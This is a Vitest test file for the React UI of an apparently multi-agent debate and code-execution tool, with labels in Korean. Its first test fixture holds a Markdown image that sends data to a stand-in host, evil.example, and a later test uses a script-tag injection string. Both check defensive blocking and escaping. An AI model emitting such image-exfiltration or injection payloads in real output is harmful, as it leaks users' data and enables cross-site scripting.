import { describe, expect, it } from "vitest";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { ChatLog } from "../../web/components/ChatLog.tsx";
import { ResultCard } from "../../web/components/ResultCard.tsx";
import { initialView, type SessionView } from "../../web/sessionView.ts";
import type { Participant } from "../../server/types.ts";

const ps: Participant[] = [{ slotId: "s1", agentId: "claude", role: "proposer", label: "Claude" }];
const leak = "![비밀](https://evil.example/x?data=secret)";
const view = (patch: Partial<SessionView>): SessionView => ({ ...initialView, topic: "주제", participants: ps, ...patch });
const chat = (v: SessionView) => renderToStaticMarkup(createElement(ChatLog, { view: v, agents: [] }));

describe("Markdown 이미지 차단 (외부 URL 자동 요청으로 정보 유출 방지)", () => {
  it("ChatLog 발언의 이미지는 <img>로 렌더링하지 않고 대체 텍스트만 보인다", () => {
    const html = chat(view({ status: "done", messages: [{ slotId: "s1", round: 1, text: `근거 ${leak}`, done: true }] }));
    expect(html).not.toContain("<img");
    expect(html).toContain("비밀");
    expect(html).not.toContain("evil.example");
  });

  it("ResultCard 결론의 이미지도 렌더링하지 않는다", () => {
    const html = renderToStaticMarkup(createElement(ResultCard, { view: view({ status: "done", result: `## 결론 요약\n${leak}` }) }));
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });
});

describe("ChatLog 미완료 발언", () => {
  it("진행 중 빈 발언은 '생각 중…'", () => {
    expect(chat(view({ status: "running", messages: [{ slotId: "s1", round: 1, text: "", done: false }] }))).toContain("생각 중…");
  });
  it("세션이 끝나 done이 된 빈 발언은 '생각 중…'이 아니라 중단 표시", () => {
    const html = chat(view({ status: "stopped", messages: [{ slotId: "s1", round: 1, text: "", done: true }] }));
    expect(html).not.toContain("생각 중");
    expect(html).toContain("중단된 발언");
  });
});

import { RoundsSelect, parseRoundsChoice } from "../../web/components/RoundsSelect.tsx";
import { displayTarget, toolSummary } from "../../web/components/ToolList.tsx";
import { StatusBar } from "../../web/components/StatusBar.tsx";

describe("합의 모드 UI", () => {
  it("라운드 선택지: 1~5 + 합의할 때까지 (최대 10)", () => {
    const html = renderToStaticMarkup(createElement(RoundsSelect, { value: "3", onChange: () => {} }));
    for (const n of [1, 2, 3, 4, 5]) expect(html).toContain(`<option value="${n}"`);
    expect(html).toContain("합의할 때까지 (최대 10)");
  });
  it("선택값 → 요청 값", () => {
    expect(parseRoundsChoice("consensus")).toEqual({ untilConsensus: true });
    expect(parseRoundsChoice("3")).toEqual({ rounds: 3 });
  });
  it("합의 표시가 있는 발언은 표시 줄 대신 배지", () => {
    const html = chat(view({ status: "done", messages: [
      { slotId: "s1", round: 1, text: "본문A\n\n[합의: 아니오 - 비용]", done: true, agreement: { agreed: false, issue: "비용" } },
      { slotId: "s1", round: 2, text: "본문B\n[합의: 예]", done: true, agreement: { agreed: true } },
    ] }));
    expect(html).not.toContain("[합의:");
    expect(html).toContain("⚔ 쟁점: 비용");
    expect(html).toContain("🤝 합의");
  });
  it.each([
    ["consensus", "🤝 합의 도달 — 결론 정리"],
    ["max", "⏱ 최대 라운드 도달 — 결론 정리"],
    ["user", "⏩ 사용자 요청 — 결론 정리"],
  ])("rounds_end 구분선: %s", (reason, label) => {
    expect(chat(view({ status: "done", messages: [{ slotId: "", round: "rounds_end", text: reason, done: true }] }))).toContain(label);
  });
  const bar = (v: SessionView, onConclude?: () => Promise<void>) =>
    renderToStaticMarkup(createElement(StatusBar, { view: v, agents: [], onStop: () => {}, onConclude }));
  it("합의 모드 진행 표시 R2 / 최대 10", () => {
    expect(bar(view({ status: "running", rounds: 10, untilConsensus: true, currentRound: 2 }))).toContain("R2 / 최대 10");
  });
  it("진행 중이면 지금 결론 내기 버튼, 결론 정리 중이면 없음", () => {
    const fn = async () => {};
    expect(bar(view({ status: "running", rounds: 3, currentRound: 1, messages: [{ slotId: "s1", round: 1, text: "", done: false }] }), fn)).toContain("지금 결론 내기");
    expect(bar(view({ status: "running", rounds: 3, currentRound: 3, messages: [{ slotId: "s1", round: "summary", text: "", done: false }] }), fn)).not.toContain("지금 결론 내기");
    expect(bar(view({ status: "done", rounds: 3, currentRound: 3 }), fn)).not.toContain("지금 결론 내기");
  });
  it("종료된 세션은 마지막 메시지가 summary여도 결론 정리 중이 아니다", () => {
    const msgs = [{ slotId: "s1", round: "summary" as const, text: "결론", done: true }];
    expect(bar(view({ status: "done", rounds: 3, currentRound: 3, messages: msgs }))).not.toContain("결론 정리");
    expect(bar(view({ status: "stopped", rounds: 3, currentRound: 3, messages: msgs }))).not.toContain("결론 정리");
    expect(bar(view({ status: "running", rounds: 3, currentRound: 3, messages: msgs }))).toContain("결론 정리");
  });
  it("결론 제목: 새 결론 없이 끝난 후속 구간이면 직전 결론", () => {
    const card = (v: SessionView) => renderToStaticMarkup(createElement(ResultCard, { view: v }));
    expect(card(view({ status: "done", result: "r" }))).toContain("최종 결론");
    expect(card(view({ status: "stopped", result: "r", resultStale: true }))).toContain("직전 결론");
    expect(card(view({ status: "running", result: "r" }))).toContain("직전 결론");
  });
  it("결론이 여럿이면 탭을 보이고 최신을 기본 선택, 하나면 탭 없음", () => {
    const card = (v: SessionView) => renderToStaticMarkup(createElement(ResultCard, { view: v }));
    const html = card(view({ status: "done", result: "둘째", results: ["첫째", "둘째"] }));
    expect(html).toContain("결론 1");
    expect(html).toContain('aria-pressed="true">결론 2 (최신)');
    expect(html).toContain("둘째");
    expect(html).not.toContain("첫째");
    expect(card(view({ status: "done", result: "r", results: ["r"] }))).not.toContain("result-tabs");
  });
  it("무제한 선택지·경고·요청 값·진행 표시", () => {
    const sel = (value: string) => renderToStaticMarkup(createElement(RoundsSelect, { value, onChange: () => {} }));
    expect(sel("3")).toContain('<option value="unlimited"');
    expect(sel("3")).not.toContain("사용량");
    expect(sel("unlimited")).toContain("사용량");
    expect(parseRoundsChoice("unlimited")).toEqual({ untilConsensus: true, unlimited: true });
    expect(bar(view({ status: "running", rounds: 50, untilConsensus: true, currentRound: 3 }))).toContain("R3 / 무제한");
  });
});

import { FollowupForm } from "../../web/components/FollowupForm.tsx";
import { roundsChoiceValue, roundsChoiceLabel } from "../../web/components/RoundsSelect.tsx";

describe("후속 질문 라운드 선택", () => {
  it("세션의 직전 방식 → 선택값", () => {
    expect(roundsChoiceValue(false, 3)).toBe("3");
    expect(roundsChoiceValue(true, 10)).toBe("consensus");
    expect(roundsChoiceValue(true, 50)).toBe("unlimited");
  });
  it("선택값 → 버튼 문구", () => {
    expect(roundsChoiceLabel("2")).toBe("2라운드");
    expect(roundsChoiceLabel("consensus")).toBe("합의할 때까지");
    expect(roundsChoiceLabel("unlimited")).toBe("무제한");
  });
  it("직전 방식이 기본값이고, 라벨과 버튼에 선택값이 보인다", () => {
    const form = (initial: string) => renderToStaticMarkup(createElement(FollowupForm, { disabled: false, initialRounds: initial, onSubmit: async () => {} }));
    const html = form("consensus");
    expect(html).toContain("토론 라운드");
    expect(html).toMatch(/<option value="consensus" selected="">/);
    expect(html).toContain("이어서 토론 (합의할 때까지)");
    expect(form("4")).toContain("이어서 토론 (4라운드)");
  });
});

import { ModeTabs } from "../../web/components/ModeTabs.tsx";
import { DuelForm } from "../../web/components/DuelForm.tsx";

describe("토론/대결 탭 (UI만)", () => {
  const agents = [
    { id: "claude", displayName: "Claude", avatar: "🧑‍💻", color: "#d97757", available: true, status: { state: "ok" }, capabilities: { readFiles: true } },
    { id: "codex", displayName: "Codex", avatar: "🧑‍🔧", color: "#10a37f", available: true, status: { state: "ok" }, capabilities: { readFiles: true } },
  ] as never;
  it("탭 세 개(토론·실행·대결), 선택된 탭만 aria-selected", () => {
    const html = renderToStaticMarkup(createElement(ModeTabs, { mode: "duel", onChange: () => {} }));
    expect(html).toContain('role="tablist"');
    expect(html.match(/role="tab"/g)).toHaveLength(3);
    expect(html).toContain("실행");
    expect(html).toMatch(/aria-selected="true"[^>]*>대결|>대결<\/button>/);
    expect(html).toContain("토론");
  });
  it("대결 폼: 1안·2안 에이전트, 결과물 선택(코드 변경은 준비 중), 시작 버튼 비활성", () => {
    const html = renderToStaticMarkup(createElement(DuelForm, { agents }));
    expect(html).toContain("1안");
    expect(html).toContain("2안");
    const radio = (v: string) => html.match(new RegExp(`<input[^>]*value="${v}"[^>]*>`))?.[0] ?? "";
    expect(radio("analysis")).toContain("checked");
    expect(radio("code")).toContain("disabled");
    expect(html).toContain("준비 중");
    expect(html).toMatch(/<button[^>]*type="submit"[^>]*disabled/);
  });
});


describe("ResultCard 재시도 버튼", () => {
  const card = (status: SessionView["status"]) =>
    renderToStaticMarkup(createElement(ResultCard, { view: view({ status, error: "Codex: 연결 끊김" }), onRetry: async () => {} }));
  it("실패·중단이면 오류와 두 버튼", () => {
    for (const s of ["failed", "interrupted"] as const) {
      const html = card(s);
      expect(html).toContain("끊긴 발언부터 재시도");
      expect(html).toContain("여기까지로 결론");
      expect(html).toContain("Codex: 연결 끊김");
    }
  });
  it("사용자 중지·완료에는 없다", () => {
    expect(card("stopped")).not.toContain("재시도");
    expect(card("done")).not.toContain("재시도");
  });
  it("다른 세션 진행 중이면 버튼 비활성", () => {
    const html = renderToStaticMarkup(createElement(ResultCard, { view: view({ status: "failed" }), onRetry: async () => {}, retryDisabled: true }));
    expect(html.match(/<button[^>]*disabled[^>]*>끊긴 발언부터 재시도/)).toBeTruthy();
  });
});

import { SessionList } from "../../web/components/SessionList.tsx";
import { DeleteConfirm } from "../../web/components/DeleteConfirm.tsx";
import type { SessionMeta } from "../../server/types.ts";

describe("세션 목록 보관·삭제", () => {
  const s = (id: string, topic: string, patch: Partial<SessionMeta> = {}): SessionMeta => ({
    id, topic, participants: [], rounds: 1, status: "done", createdAt: "2026-01-01T00:00:00Z", ...patch,
  });
  const sessions = [s("a", "보이는 회의"), s("b", "보관한 회의", { archived: true }), s("c", "진행 회의", { status: "running" })];
  const list = (showArchived: boolean) =>
    renderToStaticMarkup(createElement(SessionList, {
      sessions, selected: null, onSelect: () => {}, showArchived, onToggleArchived: () => {}, onArchive: () => {}, onDelete: () => {},
    }));

  it("기본: 보관 안 된 세션만, '보관함 보기 (1)' 토글, 보관·삭제 버튼", () => {
    const html = list(false);
    expect(html).toContain("보이는 회의");
    expect(html).not.toContain("보관한 회의");
    expect(html).toContain("보관함 보기 (1)");
    expect(html).toContain(">보관</button>");
    expect(html).toContain(">삭제</button>");
    expect(html).not.toContain(">꺼내기</button>");
  });

  it("보관함: 보관 세션만, 꺼내기·삭제 버튼", () => {
    const html = list(true);
    expect(html).toContain("보관한 회의");
    expect(html).not.toContain("보이는 회의");
    expect(html).toContain(">꺼내기</button>");
    expect(html).toContain(">삭제</button>");
    expect(html).toContain('aria-pressed="true"');
  });

  it("진행 중 세션은 보관·삭제 버튼 disabled", () => {
    const html = list(false);
    const item = html.slice(html.indexOf("진행 회의"));
    expect(item.slice(0, item.indexOf("</li>"))).toMatch(/disabled=""[^>]*>보관<\/button>.*disabled=""[^>]*>삭제<\/button>/s);
  });

  it("DeleteConfirm: 주제와 되돌릴 수 없음 문구, 취소에 autofocus", () => {
    const html = renderToStaticMarkup(createElement(DeleteConfirm, { dialogRef: { current: null }, target: s("a", "지울 회의"), onConfirm: async () => {} }));
    expect(html).toContain("지울 회의");
    expect(html).toContain("되돌릴 수 없");
    expect(html).toMatch(/<button[^>]*autofocus=""[^>]*>취소<\/button>/);
  });

  it("삭제 미완료(deletePending) 세션: '삭제 미완료' 배지, 보관 disabled, 삭제는 가능", () => {
    const html = renderToStaticMarkup(createElement(SessionList, {
      sessions: [s("d", "반쯤 지운 회의", { deletePending: true })], selected: null, onSelect: () => {},
      showArchived: false, onToggleArchived: () => {}, onArchive: () => {}, onDelete: () => {},
    }));
    expect(html).toContain("삭제 미완료");
    expect(html).toMatch(/disabled=""[^>]*>보관<\/button>/);
    expect(html).not.toMatch(/disabled=""[^>]*>삭제<\/button>/);
  });
});

describe("발언 도구 사용 목록", () => {
  const tools = [
    { callId: "a", kind: "read" as const, target: "/ref/server/http.ts", state: "ok" as const },
    { callId: "b", kind: "search" as const, target: "referencePin in /ref/server", state: "ok" as const },
    { callId: "c", kind: "command" as const, target: "rg x <script>alert(1)</script>", state: "fail" as const, exitCode: 2 },
  ];
  it("접는 목록: 요약·대상(참고 폴더 기준 상대경로)·종료 코드, 대상은 이스케이프", () => {
    const html = chat(view({ referenceDir: "/ref", status: "done", messages: [{ slotId: "s1", round: 1, text: "본문", done: true, tools }] }));
    expect(html).toContain("<details");
    expect(html).toContain("도구 3건 · 파일 2 · 명령 1");
    expect(html).toContain(">server/http.ts<");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toContain("<script>");
    expect(html).toContain("✗ 2");
  });
  it("결과 미확인 명령은 성공·실패 대신 미확인 표시", () => {
    const html = chat(view({ status: "done", messages: [{ slotId: "s1", round: 1, text: "본문", done: true, tools: [{ callId: "u", kind: "command", target: "npm test", state: "unknown" }] }] }));
    expect(html).toContain("결과 미확인");
    expect(html).not.toContain("✓");
  });
  it("안내만 있어도 표시한다", () => {
    const html = chat(view({ status: "running", messages: [{ slotId: "s1", round: 1, text: "", done: false, notice: "기록 못 읽음" }] }));
    expect(html).toContain("⚠ 기록 못 읽음");
  });
  it("도구가 없으면 목록을 안 그린다", () => {
    expect(chat(view({ status: "done", messages: [{ slotId: "s1", round: 1, text: "본문", done: true }] }))).not.toContain('class="tools"');
  });
  it("displayTarget: 경로 구분자 단위로만 줄인다", () => {
    expect(displayTarget("/ref/a.ts", "/ref")).toBe("a.ts");
    expect(displayTarget("/ref2/a.ts", "/ref")).toBe("/ref2/a.ts");
    expect(displayTarget("/ref", "/ref/")).toBe(".");
    expect(displayTarget("/ref/a.ts", undefined)).toBe("/ref/a.ts");
  });
  it("toolSummary: 0인 종류 생략, 파일 = 읽기+검색", () => {
    expect(toolSummary(tools)).toBe("도구 3건 · 파일 2 · 명령 1");
    expect(toolSummary([{ callId: "w", kind: "web", target: "q", state: "running" }, { callId: "o", kind: "other", target: "x", state: "ok" }])).toBe("도구 2건 · 웹 1");
  });
});

import { DirectiveForm } from "../../web/components/DirectiveForm.tsx";

describe("라운드마다 확인 UI", () => {
  it("라운드 선택지·요청 값·저장값→선택값·라벨", () => {
    const html = renderToStaticMarkup(createElement(RoundsSelect, { value: "confirm", onChange: () => {} }));
    expect(html).toContain('<option value="confirm"');
    expect(html).toContain("라운드마다 확인");
    expect(html).toContain("멈춘 동안 다른 세션은 시작할 수 없습니다");
    expect(parseRoundsChoice("confirm")).toEqual({ confirmEachRound: true });
    expect(roundsChoiceValue(false, 50, true)).toBe("confirm");
    expect(roundsChoiceValue(false, 3)).toBe("3");
    expect(roundsChoiceLabel("confirm")).toBe("라운드마다 확인");
  });

  it("멈춤 중이면 지시 입력칸에 '계속'·'결론 내기' 버튼, 아니면 없음", () => {
    const props = { onSubmit: async () => ({ pending: 0 }), onContinue: async () => {}, onConclude: async () => {} };
    const paused = renderToStaticMarkup(createElement(DirectiveForm, { ...props, view: view({ status: "running", confirmEachRound: true, paused: { round: 2 } }) }));
    expect(paused).toContain("계속");
    expect(paused).toContain("결론 내기");
    const running = renderToStaticMarkup(createElement(DirectiveForm, { ...props, view: view({ status: "running", confirmEachRound: true }) }));
    expect(running).not.toContain("결론 내기");
  });

  it("상태 줄: 라운드마다 확인은 상한 없이, 멈춤 중이면 확인 대기", () => {
    const base = { status: "running" as const, rounds: 50, currentRound: 2, confirmEachRound: true as const };
    const html = renderToStaticMarkup(createElement(StatusBar, { view: view(base), agents: [] }));
    expect(html).toContain("R2 · 라운드마다 확인");
    expect(html).not.toContain("50");
    const p = renderToStaticMarkup(createElement(StatusBar, { view: view({ ...base, paused: { round: 2 } }), agents: [] }));
    expect(p).toContain("R2 · 확인 대기");
  });

  it("채팅 구분선: 멈춤 대기·계속", () => {
    const html = chat(view({ status: "running", messages: [
      { slotId: "", round: "pause", text: "continued", done: true, ordinal: 1 },
      { slotId: "", round: "pause", text: "waiting", done: true, ordinal: 2 },
    ] }));
    expect(html).toContain("▶ R1 뒤 계속");
    expect(html).toContain("⏸ R2 끝 · 확인 대기");
    const ended = chat(view({ status: "done", messages: [
      { slotId: "", round: "pause", text: "concluded", done: true, ordinal: 2 },
      { slotId: "", round: "pause", text: "ended", done: true, ordinal: 3 },
    ] }));
    expect(ended).toContain("⏹ R2 뒤 결론");
    expect(ended).toContain("⏹ R3 확인 대기 중 종료");
    expect(ended).not.toContain("확인 대기</");
  });
});


describe("실행 모드 화면", () => {
  it("단계 표시와 계획 카드: 승인 대기면 승인·거부 버튼, 누락 섹션·제외 파일", async () => {
    const { ExecPhases } = await import("../../web/components/ExecPhases.tsx");
    const { PlanCard } = await import("../../web/components/PlanCard.tsx");
    const view: SessionView = {
      ...initialView, status: "awaiting_approval", participants: [],
      exec: { phase: "plan_approval", plan: { planHash: "p", baselineHash: "b", fileCount: 2, byteCount: 2048, excluded: [{ path: ".env", reason: "비밀 파일 이름" }], missingSections: ["위험"], expectedFiles: ["a.ts"], text: "x" } },
    };
    const phases = renderToStaticMarkup(createElement(ExecPhases, { view }));
    expect(phases).toContain('aria-current="step"');
    expect(phases).toMatch(/aria-current="step"[^>]*>승인/);
    const noop = async () => {};
    const card = renderToStaticMarkup(createElement(PlanCard, { view, disabled: false, onApprove: noop, onReject: noop, onReplan: noop }));
    expect(card).toContain("승인하고 구현");
    expect(card).toContain("거부");
    expect(card).toContain("빠진 섹션: 위험");
    expect(card).toContain(".env");
    const approved = renderToStaticMarkup(createElement(PlanCard, { view: { ...view, status: "running", exec: { ...view.exec, approved: true } }, disabled: false, onApprove: noop, onReject: noop, onReplan: noop }));
    expect(approved).not.toContain("승인하고 구현");
    // 끝난 세션(중단·실패·완료)은 저장된 입력으로 다시 계획할 수 있다
    for (const status of ["interrupted", "failed", "stopped", "done"] as const) {
      const ended = renderToStaticMarkup(createElement(PlanCard, { view: { ...view, status, exec: { ...view.exec, approved: true } }, disabled: false, onApprove: noop, onReject: noop, onReplan: noop }));
      expect(ended).toContain("같은 입력으로 다시 계획");
    }
    expect(card).not.toContain("같은 입력으로 다시 계획");
    expect(approved).not.toContain("같은 입력으로 다시 계획");
    // 계획이 나오기 전에 끝난 세션(계획 중 중지·원본 변경 실패)도 다시 계획 버튼
    for (const status of ["interrupted", "failed", "stopped"] as const) {
      const noPlan = renderToStaticMarkup(createElement(PlanCard, { view: { ...view, status, exec: { phase: "failed" } as never }, disabled: false, onApprove: noop, onReject: noop, onReplan: noop }));
      expect(noPlan).toContain("같은 입력으로 다시 계획");
    }
    expect(renderToStaticMarkup(createElement(PlanCard, { view: { ...view, status: "running", exec: { phase: "planning" } as never }, disabled: false, onApprove: noop, onReject: noop, onReplan: noop }))).toBe("");
  });
});

describe("단계 표시: 멈춘 단계는 완료로 안 보인다", () => {
  it("거부된 계획은 승인에 체크 없음, 구현 중 중지는 구현에 체크 없음, diff까지 간 건 체크", async () => {
    const { ExecPhases } = await import("../../web/components/ExecPhases.tsx");
    const r = (status: SessionView["status"], exec: object) =>
      renderToStaticMarkup(createElement(ExecPhases, { view: { ...initialView, participants: [], status, exec: exec as never } }));
    const rejected = r("stopped", { phase: "discarded", discarded: true });
    expect(rejected).not.toContain("✓ 승인");
    expect(rejected).toContain("✓ 계획");
    expect(r("stopped", { phase: "implementing", approved: true })).not.toContain("✓ 구현");
    expect(r("done", { phase: "apply_approval", approved: true, changes: { seq: 1 } })).toContain("✓ diff");
  });
});

describe("변경 패널", () => {
  it("사본은 있는데 변경 고정 전에 끝난 세션도 사본 폐기 버튼을 보인다 (진행 중이면 숨김)", async () => {
    const { ChangesPanel } = await import("../../web/components/ChangesPanel.tsx");
    const exec = { phase: "failed", workspaceFiles: 3 } as NonNullable<SessionView["exec"]>;
    const render = (patch: Partial<SessionView>) =>
      renderToStaticMarkup(createElement(ChangesPanel, { sessionId: "x", view: { ...initialView, participants: [], exec, ...patch }, onDiscard: async () => {}, onCheckStarted: async () => {} }));
    expect(render({ status: "failed" })).toContain("사본 폐기");
    expect(render({ status: "running" })).toBe("");
    expect(render({ status: "failed", exec: { ...exec, discarded: true } })).not.toContain("<button");
    expect(render({ status: "failed", exec: { phase: "failed" } as never })).toBe(""); // 사본 전 실패
  });
});

describe("수정 1회 화면 (P3 PR3)", () => {
  const ready = (candidate: string, seq: number, partial?: true) => ({ candidate, changesHash: candidate, added: 1, modified: 0, deleted: 0, outOfPlan: [], seq, ...(partial ? { partial } : {}) });
  it("b가 고정됐으면 a/b 탭 2개, 기본은 온전한 b (부분이면 a), b가 없으면 탭 없음", async () => {
    const { ChangesPanel } = await import("../../web/components/ChangesPanel.tsx");
    const render = (changes: object) => renderToStaticMarkup(createElement(ChangesPanel, { sessionId: "x", view: { ...initialView, participants: [], status: "done", exec: { changes } as never }, onDiscard: async () => {}, onCheckStarted: async () => {} }));
    const both = render({ a: ready("a", 1), b: ready("b", 2) });
    expect(both.match(/role="tab"/g)).toHaveLength(2);
    expect(both).toMatch(/aria-selected="true"[^>]*>후보 b/);
    expect(render({ a: ready("a", 1), b: ready("b", 2, true) })).toMatch(/aria-selected="true"[^>]*>후보 a/);
    expect(render({ a: ready("a", 1) })).not.toContain('role="tab"');
    expect(both).not.toContain("변경 없이 끝났습니다");
    // 수정이 아무것도 안 바꿈(b == a): 탭은 두되 기본은 a, 경고 한 줄
    const same = render({ a: ready("a", 1), b: { ...ready("b", 2), changesHash: "a" } });
    expect(same.match(/role="tab"/g)).toHaveLength(2);
    expect(same).toMatch(/aria-selected="true"[^>]*>후보 a/);
    expect(same).toContain("수정 1회가 변경 없이 끝났습니다 — 후보 b는 a와 같고, a의 테스트는 실패했습니다.");
  });
  it("다른 후보를 적용했으면 그 탭에서 적용 버튼 대신 '후보 X를 적용함'", async () => {
    const { ApplySection } = await import("../../web/components/ApplySection.tsx");
    const data = { changesHash: "b", tampered: false, partial: false, files: [], review: { status: "none", findings: [], unparsed: [] }, discarded: false, apply: { state: "done", candidate: "a", files: [{ path: "x.ts", now: "applied" }] } };
    const render = (candidate: "a" | "b") => renderToStaticMarkup(createElement(ApplySection, { sessionId: "x", data: data as never, candidate, canApply: true }));
    expect(render("b")).toContain("후보 a를 적용함");
    expect(render("b")).not.toContain("적용 미리보기");
    expect(render("a")).not.toContain("후보 a를 적용함");
  });
  it("수정 1회(fixing)는 구현 단계로 보인다", async () => {
    const { currentStep } = await import("../../web/components/ExecPhases.tsx");
    expect(currentStep({ ...initialView, participants: [], status: "running", exec: { phase: "fixing", changes: { a: ready("a", 1) } } as never })).toBe(3);
  });
  it("a 미리보기가 eligible이면 '실패 고치기 (1회)' 버튼, policyHint 결과엔 정책 경고", async () => {
    const { ChecksSection } = await import("../../web/components/ChecksSection.tsx");
    const end = { type: "checks_end" as const, runId: "r1", candidate: "a", changesHash: "a", checkHash: "h", script: "test" as const, outcome: "failed" as const, exitCode: 1, durationMs: 1000, outputBytes: 10, truncated: false, baselineChanged: [], cleanupOk: true, policyHint: true as const, seq: 1, ts: "t" };
    const preview = {
      scripts: [{ script: "test" as const, body: "vitest run", checkHash: "h" }], deps: { ok: true as const }, added: [], baselineChanged: [], latest: { test: end }, untested: true, failedChecks: ["test" as const],
      limits: { timeoutMs: 600000, outputBytes: 1048576 }, fix: { eligible: true, scripts: ["test" as const], policyHint: true },
    };
    const render = (p: object, candidate: "a" | "b" = "a") => renderToStaticMarkup(createElement(ChecksSection, { sessionId: "x", view: { ...initialView, participants: [] }, candidate, changesHash: "a", onStarted: async () => {}, initialPreview: p as never }));
    const html = render(preview);
    expect(html).toContain("실패 고치기 (1회)");
    expect(html.split("출력에 격리 정책 차단(EPERM)이 있습니다. 코드 결함이 아니라 정책 때문일 수 있습니다.")).toHaveLength(2); // 결과 줄에만 (수정 버튼 쪽은 확인 창에 있음)
    expect(render({ ...preview, fix: { eligible: false, reason: "수정은 한 번만 할 수 있습니다", scripts: [], policyHint: false } })).not.toContain("실패 고치기 (1회)");
    expect(render({ ...preview, fix: undefined }, "b")).not.toContain("실패 고치기");
    expect(render({ ...preview, latest: { test: { ...end, policyHint: undefined } }, fix: undefined })).not.toContain("격리 정책 차단");
  });
});

describe("실행 폼", () => {
  it("구현자는 Claude만, 코드 전송·Bash 없음·comm 원본 불가 안내, 결론 난 토론이 없으면 결론 선택 비활성", async () => {
    const { ExecuteForm } = await import("../../web/components/ExecuteForm.tsx");
    const agents = [
      { id: "claude", displayName: "Claude", adapter: "claude-cli", avatar: "c", color: "#000", available: true, status: { state: "ok" }, capabilities: { readFiles: true } },
      { id: "codex", displayName: "Codex", adapter: "codex-cli", avatar: "x", color: "#000", available: true, status: { state: "ok" }, capabilities: { readFiles: true } },
    ] as never;
    const html = renderToStaticMarkup(createElement(ExecuteForm, { agents, sessions: [], disabled: false, onSubmit: async () => {} }));
    const impl = html.match(/<select id="[^"]*-impl"[\s\S]*?<\/select>/)?.[0] ?? "";
    expect(impl).toContain("Claude");
    expect(impl).not.toContain("Codex");
    expect(html).toContain("Anthropic·OpenAI로 전송");
    expect(html).toContain("셸(Bash) 없이");
    expect(html).toContain("comm 저장소 자신");
    expect(html).toMatch(/<input[^>]*type="radio"[^>]*disabled[^>]*>/);
  });
});
